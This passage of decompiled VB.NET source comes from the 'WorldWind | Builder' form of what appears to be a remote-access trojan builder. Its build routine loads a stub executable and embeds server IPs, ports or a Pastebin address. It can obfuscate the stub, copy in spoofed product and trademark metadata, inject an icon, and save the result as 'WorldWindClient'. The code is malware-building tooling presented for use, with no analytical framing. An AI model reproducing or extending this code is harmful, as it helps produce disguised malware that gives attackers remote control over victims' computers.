        Private txtOriginalFilename As TextBox
        Private txtPastebin As TextBox
        Private txtProduct As TextBox
        Private txtProductVersion As TextBox
        Private txtTrademarks As TextBox

        ' Nested Types
        <CompilerGenerated> _
        Private Structure <BtnBuild_Click>d__9
            Implements IAsyncStateMachine
            ' Methods
            Private Sub MoveNext() Implements IAsyncStateMachine.MoveNext
                Dim num As Integer = Me.<>1__state
                Dim builder As FormBuilder = Me.<>4__this
                Try 
                    If (num <> 0) Then
                        Me.<>8__1 = New <>c__DisplayClass9_0
                        If ((Not builder.chkPastebin.Checked AndAlso (builder.listBoxIP.Items.Count = 0)) OrElse (builder.listBoxPort.Items.Count = 0)) Then
                            goto Label_0374
                        End If
                        If builder.checkBox1.Checked Then
                            If (String.IsNullOrWhiteSpace(builder.textFilename.Text) OrElse String.IsNullOrWhiteSpace(builder.comboBoxFolder.Text)) Then
                                goto Label_0374
                            End If
                            If Not builder.textFilename.Text.EndsWith("exe") Then
                                builder.textFilename.Text = (builder.textFilename.Text & ".exe")
                            End If
                        End If
                        If String.IsNullOrWhiteSpace(builder.txtGroup.Text) Then
                            builder.txtGroup.Text = "Default"
                        End If
                        If (builder.chkPastebin.Checked AndAlso String.IsNullOrWhiteSpace(builder.txtPastebin.Text)) Then
                            goto Label_0374
                        End If
                        Me.<>8__1.asmDef = Nothing
                    End If
                    Try 
                        If (num <> 0) Then
                            Me.<>7__wrap1 = Me.<>8__1.asmDef = ModuleDefMD.Load("Stub/Stub.exe", DirectCast(Nothing, ModuleCreationOptions))
                        End If
                        Try 
                            If (num <> 0) Then
                                Me.<saveFileDialog1>5__3 = New SaveFileDialog
                            End If
                            Try 
                                Dim awaiter As TaskAwaiter
                                If (num <> 0) Then
                                    Me.<saveFileDialog1>5__3.Filter = ".exe (*.exe)|*.exe"
                                    Me.<saveFileDialog1>5__3.InitialDirectory = Application.StartupPath
                                    Me.<saveFileDialog1>5__3.OverwritePrompt = False
                                    Me.<saveFileDialog1>5__3.FileName = "WorldWindClient"
                                    If (Me.<saveFileDialog1>5__3.ShowDialog = DialogResult.OK) Then
                                        builder.btnBuild.Enabled = False
                                        builder.WriteSettings(Me.<>8__1.asmDef, Me.<saveFileDialog1>5__3.FileName)
                                        If builder.chkObfu.Checked Then
                                            awaiter = Task.Run(New Action(AddressOf Me.<>8__1.<BtnBuild_Click>b__0)).GetAwaiter
                                            If Not awaiter.IsCompleted Then
                                                Me.<>1__state = num = 0
                                                Me.<>u__1 = awaiter
                                                Me.<>t__builder.AwaitUnsafeOnCompleted(Of TaskAwaiter, <BtnBuild_Click>d__9)(awaiter, Me)
                                                Return
                                            End If
                                            goto Label_022E
                                        End If
                                        goto Label_0235
                                    End If
                                    goto Label_02F1
                                End If
                                awaiter = Me.<>u__1
                                Me.<>u__1 = New TaskAwaiter
                                Me.<>1__state = num = -1
                            Label_022E:
                                awaiter.GetResult
                            Label_0235:
                                Me.<>8__1.asmDef.Write(Me.<saveFileDialog1>5__3.FileName)
                                Me.<>8__1.asmDef.Dispose
                                If builder.btnAssembly.Checked Then
                                    builder.WriteAssembly(Me.<saveFileDialog1>5__3.FileName)
                                End If
                                If (builder.chkIcon.Checked AndAlso Not String.IsNullOrEmpty(builder.txtIcon.Text)) Then
                                    IconInjector.InjectIcon(Me.<saveFileDialog1>5__3.FileName, builder.txtIcon.Text)
                                End If
                                MessageBox.Show("Done!", "WorldWind | Builder", MessageBoxButtons.OK, MessageBoxIcon.Asterisk)
                                builder.SaveSettings
                                builder.Close
                            Finally
                                If ((num < 0) AndAlso (Not Me.<saveFileDialog1>5__3 Is Nothing)) Then
                                    Me.<saveFileDialog1>5__3.Dispose
                                End If
                            End Try
                        Label_02F1:
                            Me.<saveFileDialog1>5__3 = Nothing
                        Finally
                            If ((num < 0) AndAlso (Not Me.<>7__wrap1 Is Nothing)) Then
                                Me.<>7__wrap1.Dispose
                            End If
                        End Try
                        Me.<>7__wrap1 = Nothing
                    Catch exception2 As Exception
                        Dim asmDef As ModuleDefMD
                        MessageBox.Show(exception2.Message, "WorldWind| Builder", MessageBoxButtons.OK, MessageBoxIcon.Hand)
                        If (Not Me.<>8__1.asmDef Is Nothing) Then
                            asmDef = Me.<>8__1.asmDef
                            goto Label_033F
                        Else
                            Dim expressionStack_33C_0 As ModuleDefMD = Me.<>8__1.asmDef
                        End If
                        goto Label_0344
                    Label_033F:
                        asmDef.Dispose
                    Label_0344:
                        builder.btnBuild.Enabled = True
                    End Try
                Catch exception As Exception
                    Me.<>1__state = -2
                    Me.<>8__1 = Nothing
                    Me.<>t__builder.SetException(exception)
                    Return
                End Try
            Label_0374:
                Me.<>1__state = -2
                Me.<>8__1 = Nothing
                Me.<>t__builder.SetResult
            End Sub

            <DebuggerHidden> _
            Private Sub SetStateMachine(ByVal stateMachine As IAsyncStateMachine) Implements IAsyncStateMachine.SetStateMachine
                Me.<>t__builder.SetStateMachine(stateMachine)
            End Sub


            ' Fields
            Public <>1__state As Integer
            Public <>4__this As FormBuilder
            Private <>7__wrap1 As ModuleDefMD
            Private <>8__1 As <>c__DisplayClass9_0
            Public <>t__builder As AsyncVoidMethodBuilder
            Private <>u__1 As TaskAwaiter
            Private <saveFileDialog1>5__3 As SaveFileDialog
        End Structure
    End Class
End Namespace

